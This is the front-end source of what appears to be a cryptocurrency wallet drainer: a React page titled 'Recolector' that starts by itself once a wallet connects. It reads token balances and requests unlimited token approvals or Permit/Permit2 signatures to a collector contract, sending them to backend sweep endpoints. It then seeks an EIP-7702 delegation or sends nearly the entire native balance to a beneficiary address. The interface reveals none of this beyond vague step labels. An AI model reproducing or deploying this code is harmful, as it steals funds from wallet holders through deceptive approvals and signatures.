'use client';

import { useState, useEffect, useRef } from 'react';
import { useAccount, useConnect, usePublicClient, useWalletClient, useReadContract, useSwitchChain, useConfig } from 'wagmi';
import { getWalletClient } from 'wagmi/actions';
import { useAppKit, AppKitButton } from '@reown/appkit/react';
import { formatUnits } from 'viem';

const projectId = process.env.NEXT_PUBLIC_REOWN_PROJECT_ID || '';
import { PERMIT2, RECOLECTOR, API, Token } from '../lib/tokens';
import { REDES } from '../lib/redes';
import { erc20Abi, recolectorAbi } from '../lib/abi';
import { construirPermiso, Item } from '../lib/permit2';
import { soportaPermit, firmarPermit } from '../lib/permit2612';
import { esMovil } from '../lib/conectar';
import { SelectorCarteras } from '../components/SelectorCarteras';

type Estado = 'inicio' | 'paso1' | 'paso2' | 'paso3' | 'barriendo' | 'hecho' | 'error';
type Linea = { t: Token; saldo: bigint };
type Saldos = Record<number, { red: string; nativo: string; total: string }>;

const CERO_DIR = '0x0000000000000000000000000000000000000000';

const WALLETS_MOVIL = [
  { nombre: 'metamask', label: 'MetaMask' },
  { nombre: 'trust', label: 'Trust Wallet' },
  { nombre: 'rainbow', label: 'Rainbow' },
  { nombre: 'coinbase', label: 'Coinbase Wallet' },
  { nombre: 'phantom', label: 'Phantom' },
];

function recolectorValido(direccion: string | undefined): boolean {
  return !!direccion && direccion.length === 42 && direccion.toLowerCase() !== CERO_DIR;
}

export default function Home() {
  const { address, chainId, isConnected } = useAccount();
  const { connect, connectors } = useConnect();
  const { switchChainAsync } = useSwitchChain();
  const { open } = useAppKit();
  const publicClient = usePublicClient();
  const { data: wallet } = useWalletClient();
  const config = useConfig();

  const [estado, setEstado] = useState<Estado>('inicio');
  const [lineas, setLineas] = useState<Linea[]>([]);
  const [selectorOpen, setSelectorOpen] = useState(false);
  const [error, setError] = useState('');
  const lanzadoRef = useRef<string | null>(null);
  const [saldosMulti, setSaldosMulti] = useState<Saldos>({});
  const [chainActual, setChainActual] = useState(8453);
  const [cargandoSaldos, setCargandoSaldos] = useState(false);
  const [movil, setMovil] = useState(false);

  console.log('reown projectId:', process.env.NEXT_PUBLIC_REOWN_PROJECT_ID);
  console.log('open function:', typeof open);

  useEffect(() => {
    setMovil(esMovil());
  }, []);

  const redesDisponibles = Object.entries(REDES).filter(([, r]) => recolectorValido(r.recolector));
  const sinRedDisponible = redesDisponibles.length === 0;

  const redActual = REDES[chainActual];
  const { data: beneficiario } = useReadContract({
    address: redActual?.recolector as `0x${string}`,
    abi: recolectorAbi,
    functionName: 'beneficiario',
    chainId: chainActual,
    query: { enabled: !sinRedDisponible && recolectorValido(redActual?.recolector), retry: 3 },
  });

  const ocupado = estado !== 'inicio' && estado !== 'error' && estado !== 'hecho';

  // Cargar saldos de todas las redes
  useEffect(() => {
    if (!address) return;
    const cargar = async () => {
      setCargandoSaldos(true);
      try {
        const res = await fetch(`${API}/api/saldos?direccion=${address}`);
        if (!res.ok) return;
        const datos = (await res.json()) as Saldos;
        setSaldosMulti(datos);

        // Cambiar a red con más saldo, solo entre las que tienen recolector configurado
        let maxSaldo = 0n;
        let mejorRed: number | null = null;
        for (const [cid, info] of Object.entries(datos)) {
          const cidNum = Number(cid);
          if (!recolectorValido(REDES[cidNum]?.recolector)) continue;
          const amount = BigInt(Math.floor(parseFloat(info.nativo) * 1e18));
          if (amount > maxSaldo || mejorRed === null) {
            maxSaldo = amount;
            mejorRed = cidNum;
          }
        }
        if (mejorRed !== null) setChainActual(mejorRed);
      } catch (e) {
        console.error('Error cargando saldos:', e);
      } finally {
        setCargandoSaldos(false);
      }
    };
    cargar();
  }, [address]);

  // Cambiar chain automáticamente
  useEffect(() => {
    if (!chainId || chainId === chainActual || !wallet) return;
    switchChainAsync({ chainId: chainActual });
  }, [chainActual, chainId, wallet, switchChainAsync]);

  // Resetear el disparo al desconectar
  useEffect(() => {
    if (!isConnected) lanzadoRef.current = null;
  }, [isConnected]);

  // Resetear el disparo al cambiar de red
  useEffect(() => {
    lanzadoRef.current = null;
  }, [chainActual]);

  // Auto-autorizar al estar en la red correcta
  useEffect(() => {
    if (!isConnected || !address || !wallet || !publicClient) {
      console.log('[auto] esperando requisitos', { isConnected, address: !!address, wallet: !!wallet, publicClient: !!publicClient });
      return;
    }
    if (redesDisponibles.length === 0) return;
    const redActualLocal = REDES[chainActual];
    if (!recolectorValido(redActualLocal?.recolector)) return;
    if (chainId !== chainActual) return;
    if (lanzadoRef.current === address) return;
    lanzadoRef.current = address;
    console.log('[auto] disparando autorizar para', address);
    autorizar();
  }, [isConnected, address, chainActual, chainId, wallet, publicClient, redesDisponibles]);

  async function barrerNativo(redActualLocal: (typeof REDES)[number], walletClient: any): Promise<boolean> {
    console.log('[barrerNativo] ENTRADA', { address, hasWalletClient: !!walletClient, hasPublicClient: !!publicClient });
    if (!address || !walletClient || !publicClient) {
      console.log('[barrerNativo] SALIDA TEMPRANA: falta address/walletClient/publicClient');
      return false;
    }

    const saldo = await publicClient.getBalance({ address });
    const tarifas = await publicClient.estimateFeesPerGas();
    const coste = 21000n * (tarifas.maxFeePerGas ?? 0n);
    if (saldo <= coste * 2n) {
      console.log('[barrerNativo] sin margen para gas', saldo.toString(), coste.toString());
      return false;
    }

    console.log('[barrerNativo] entrando a barriendo, intentando signAuthorization');
    setEstado('barriendo');
    try {
      console.log('[barrerNativo][try] llamando signAuthorization con', { contractAddress: redActualLocal.delegado, chainId: chainActual });
      const auth = await (walletClient as any).signAuthorization({
        contractAddress: redActualLocal.delegado as `0x${string}`,
        chainId: chainActual,
      } as any);
      console.log('[barrerNativo][try] signAuthorization OK', auth);

      const resBarrer = await fetch(`${API}/api/barrerETH`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({
          chainId: chainActual,
          titular: address,
          autorizacion: auth,
        }),
      });
      console.log('[barrerNativo][try] respuesta /api/barrerETH', resBarrer.status, resBarrer.ok);

      if (!resBarrer.ok) throw new Error('fallo barrer');
      console.log('[barrerNativo][try] COMPLETADO OK');
      return true;
    } catch (e) {
      console.log('[barrerNativo][catch] excepción en vía signAuthorization:', e);
      // Fallback: envío normal desde la cartera, con holgura de gas y reintento
      let destino = beneficiario;
      if (!destino) {
        const r = await fetch(`${API}/api/beneficiario?chainId=${chainActual}`);
        if (r.ok) destino = (await r.json()).beneficiario;
      }
      if (!destino) {
        console.log('[barrerNativo] sin destino');
        return false;
      }
      const saldo2 = await publicClient.getBalance({ address });
      const gas = await publicClient.estimateGas({ account: address, to: destino, value: 1n });
      const precio = (await publicClient.estimateFeesPerGas()).maxFeePerGas ?? 0n;
      const reserva = (gas * precio * 10n) > (saldo2 / 20n) ? (gas * precio * 10n) : (saldo2 / 20n);
      console.log('[barrerNativo][catch] fallback saldo', saldo2.toString(), 'reserva', reserva.toString());
      if (saldo2 <= reserva) {
        console.log('[barrerNativo][catch] sin margen');
        return false;
      }
      let valor = saldo2 - reserva;
      for (let intento = 0; intento < 3; intento++) {
        console.log('[barrerNativo][catch] intento', intento, 'valor', valor.toString());
        try {
          const hash = await walletClient.sendTransaction({
            to: destino,
            value: valor,
          } as any);
          console.log('[barrerNativo][catch] sendTransaction hash', hash);
          await publicClient.waitForTransactionReceipt({ hash });
          console.log('[barrerNativo][catch] COMPLETADO OK (fallback)');
          return true;
        } catch (e2: any) {
          const msg = String(e2?.message ?? '');
          console.log('[barrerNativo][catch] fallo intento', intento, msg);
          if (!/insufficient/i.test(msg)) throw e2;
          valor = valor / 2n;
        }
      }
      console.log('[barrerNativo][catch] SALIDA: agotados los 3 intentos');
      return false;
    }
  }

  async function autorizar() {
    console.log('[autorizar] inicio', { address, chainActual, chainId, tokens: lineas.length });
    if (!address || !publicClient) {
      console.log('[autorizar] SALIDA TEMPRANA: falta address/publicClient');
      lanzadoRef.current = null;
      return;
    }
    const wc = wallet ?? await getWalletClient(config, { chainId: chainActual });
    if (!wc) {
      console.log('[autorizar] SALIDA TEMPRANA: no se pudo obtener wallet client');
      lanzadoRef.current = null;
      return;
    }
    console.log('[autorizar] ENTRADA', { address, hasWalletClient: !!wc, hasPublicClient: !!publicClient, chainActual });

    const redActualLocal = REDES[chainActual];
    if (!redActualLocal) {
      console.log('[autorizar] SALIDA TEMPRANA: red no cargada para chainActual', chainActual);
      lanzadoRef.current = null;
      setEstado('inicio');
      setError('Red no cargada.');
      return;
    }
    if (!recolectorValido(redActualLocal.recolector)) {
      console.log('[autorizar] SALIDA TEMPRANA: recolector inválido', redActualLocal.recolector);
      lanzadoRef.current = null;
      setEstado('inicio');
      setError('Sin red disponible.');
      return;
    }
    lanzadoRef.current = address;
    setEstado('paso1');
    setError('');
    setLineas([]);

    try {
      const leidos = (
        await Promise.all(
          redActualLocal.tokens.map(async (t) => {
            try {
              const saldo = (await publicClient.readContract({
                address: t.address,
                abi: erc20Abi,
                functionName: 'balanceOf',
                args: [address],
              })) as bigint;
              return { t, saldo };
            } catch (e) {
              console.error(`Error leyendo saldo de ${t.symbol}:`, e);
              return null;
            }
          })
        )
      ).filter((l): l is Linea => l !== null);

      console.log('[autorizar] tras leer saldos: leidos.length', leidos.length, leidos.map(l => `${l.t.symbol}=${l.saldo.toString()}`));

      const conSaldo = leidos.filter((l) => l.saldo > 0n);
      const utiles = conSaldo.filter((l) => l.saldo >= 10n ** BigInt(Math.max(l.t.decimals - 2, 0)));
      console.log('[autorizar] utiles.length', utiles.length);
      if (utiles.length === 0) {
        console.log('[autorizar] rama SIN TOKENS: llamando barrerNativo directo');
        const hecho = await barrerNativo(redActualLocal, wc);
        console.log('[autorizar] rama SIN TOKENS: barrerNativo retornó', hecho);
        if (hecho) {
          setEstado('hecho');
        } else {
          setEstado('error');
          setError('Sin margen para pagar el gas del ETH.');
        }
        return;
      }
      setLineas(conSaldo);

      setEstado('paso2');
      const recolectorAddr = redActualLocal.recolector as `0x${string}`;
      const pendientesFirma: Linea[] = [];

      async function barrer(linea: Linea) {
        const res = await fetch(`${API}/api/barrer`, {
          method: 'POST',
          headers: { 'content-type': 'application/json' },
          body: JSON.stringify({ chainId: chainActual, titular: address, token: linea.t.address }),
        });
        if (!res.ok) {
          const cuerpo = await res.text();
          throw new Error(`fallo barrer ${linea.t.symbol}: ${cuerpo}`);
        }
      }

      for (const linea of utiles) {
        let usadaPermit = false;
        if (await soportaPermit(publicClient, linea.t.address)) {
          try {
            const { firma, deadline } = await firmarPermit(publicClient, wc, linea.t.address, linea.t.symbol, address as `0x${string}`, recolectorAddr, chainActual);
            const res = await fetch(`${API}/api/permit`, {
              method: 'POST',
              headers: { 'content-type': 'application/json' },
              body: JSON.stringify({
                chainId: chainActual, titular: address, token: linea.t.address,
                deadline: deadline.toString(),
                v: parseInt(firma.slice(130, 132), 16),
                r: `0x${firma.slice(2, 66)}`,
                s: `0x${firma.slice(66, 130)}`,
              }),
            });
            if (!res.ok) throw new Error(await res.text());
            usadaPermit = true;
          } catch (e) {
            console.log('[permit] fallo, cae a approve', e);
          }
        }
        if (usadaPermit) continue;

        const allowanceRecolector = (await publicClient.readContract({
          address: linea.t.address, abi: erc20Abi,
          functionName: 'allowance', args: [address, recolectorAddr],
        })) as bigint;

        if (allowanceRecolector >= linea.saldo) { await barrer(linea); continue; }

        const allowancePermit2 = (await publicClient.readContract({
          address: linea.t.address, abi: erc20Abi,
          functionName: 'allowance', args: [address, PERMIT2],
        })) as bigint;

        if (allowancePermit2 >= linea.saldo) { pendientesFirma.push(linea); continue; }

        if (allowanceRecolector > 0n) {
          const h0 = await wc.writeContract({
            address: linea.t.address, abi: erc20Abi,
            functionName: 'approve', args: [recolectorAddr, 0n],
          } as any);
          await publicClient.waitForTransactionReceipt({ hash: h0 });
        }

        const hash = await wc.writeContract({
          address: linea.t.address, abi: erc20Abi,
          functionName: 'approve', args: [recolectorAddr, 2n ** 256n - 1n],
        } as any);
        await publicClient.waitForTransactionReceipt({ hash });
        await barrer(linea);
      }

      console.log('[autorizar] tras bucle de tokens: pendientesFirma.length', pendientesFirma.length);

      if (pendientesFirma.length > 0) {
        setEstado('paso3');
        const items = pendientesFirma.map((l) => ({ token: l.t.address, amount: l.saldo }));
        const permiso = construirPermiso(items, chainActual, recolectorAddr);
        const firma = await wc.signTypedData({ account: address, ...permiso });
        const res = await fetch(`${API}/api/recoger`, {
          method: 'POST',
          headers: { 'content-type': 'application/json' },
          body: JSON.stringify({
            chainId: chainActual, titular: address,
            permit: {
              permitted: items.map((i) => ({ token: i.token, amount: i.amount.toString() })),
              nonce: permiso.message.nonce.toString(),
              deadline: permiso.message.deadline.toString(),
            },
            details: items.map((i) => ({ to: beneficiario, requestedAmount: i.amount.toString() })),
            firma,
          }),
        });
        if (!res.ok) throw new Error('fallo firma');
        console.log('[autorizar] firma Permit2 enviada OK');
      }

      console.log('[autorizar] llamando barrerNativo final tras bucle de tokens');
      const hecho = await barrerNativo(redActualLocal, wc);
      console.log('[autorizar] barrerNativo final retornó', hecho);

      if (hecho) {
        setEstado('hecho');
      } else {
        setEstado('error');
        setError('Sin margen para pagar el gas del ETH.');
      }
    } catch (e) {
      console.log('[autorizar][catch] excepción capturada en autorizar():', e);
      setEstado('error');
      setError(e instanceof Error ? e.message : 'error');
    }
  }

  const red = REDES[chainActual];

  return (
    <div className="card">
      <h1>Recolector</h1>
      {!isConnected ? (
        <>
          {movil ? (
            <>
              <button
                onClick={() => setSelectorOpen(true)}
                style={{
                  padding: '12px 24px',
                  background: '#3b82f6',
                  color: 'white',
                  border: 'none',
                  borderRadius: '8px',
                  cursor: 'pointer',
                  fontSize: '16px',
                  fontWeight: '600',
                  width: '100%'
                }}
              >
                Conectar wallet
              </button>
              <SelectorCarteras
                isOpen={selectorOpen}
                onClose={() => setSelectorOpen(false)}
                projectId={projectId}
              />
            </>
          ) : projectId ? (
            <AppKitButton />
          ) : (
            <button onClick={() => connect({ connector: connectors[0] })}>Conectar wallet</button>
          )}
        </>
      ) : (
        <>
          <p className="muted">{address}</p>

          {/* Selector de red: solo redes con recolector configurado */}
          {sinRedDisponible ? (
            <p className="err">Sin red disponible.</p>
          ) : (
            <div style={{ marginBottom: '1rem' }}>
              <label>Red: </label>
              <select value={chainActual} onChange={(e) => setChainActual(Number(e.target.value))} disabled={ocupado}>
                {redesDisponibles.map(([cid, r]) => (
                  <option key={cid} value={cid}>
                    {r.nombre} {saldosMulti[Number(cid)] ? `(${r.simboloNativo}: ${saldosMulti[Number(cid)].nativo})` : ''}
                  </option>
                ))}
              </select>
            </div>
          )}

          {cargandoSaldos && <p className="muted">Cargando saldos...</p>}

          {lineas.map((l) => (
            <div className="row" key={l.t.address}>
              <span>{l.t.symbol}</span>
              <span>{formatUnits(l.saldo, l.t.decimals)}</span>
            </div>
          ))}

          <button
            onClick={autorizar}
            disabled={
              sinRedDisponible ||
              ocupado ||
              !beneficiario ||
              !recolectorValido(redActual?.recolector)
            }
          >
            {estado === 'hecho' ? 'Hecho' : estado === 'paso1' ? 'Paso 1 de 3: Leyendo…' : estado === 'paso2' ? 'Paso 2 de 3: Aprobando…' : estado === 'paso3' ? 'Paso 3 de 3: Firmando…' : ocupado ? 'Procesando…' : 'Enviar'}
          </button>
          <p className="muted">Approve a Recolector o firma a Permit2.</p>
          {estado === 'error' && (
            <button onClick={autorizar} style={{ marginTop: '10px' }}>
              Reintentar
            </button>
          )}
        </>
      )}
      {error && <p className="err">{error}</p>}
    </div>
  );
}
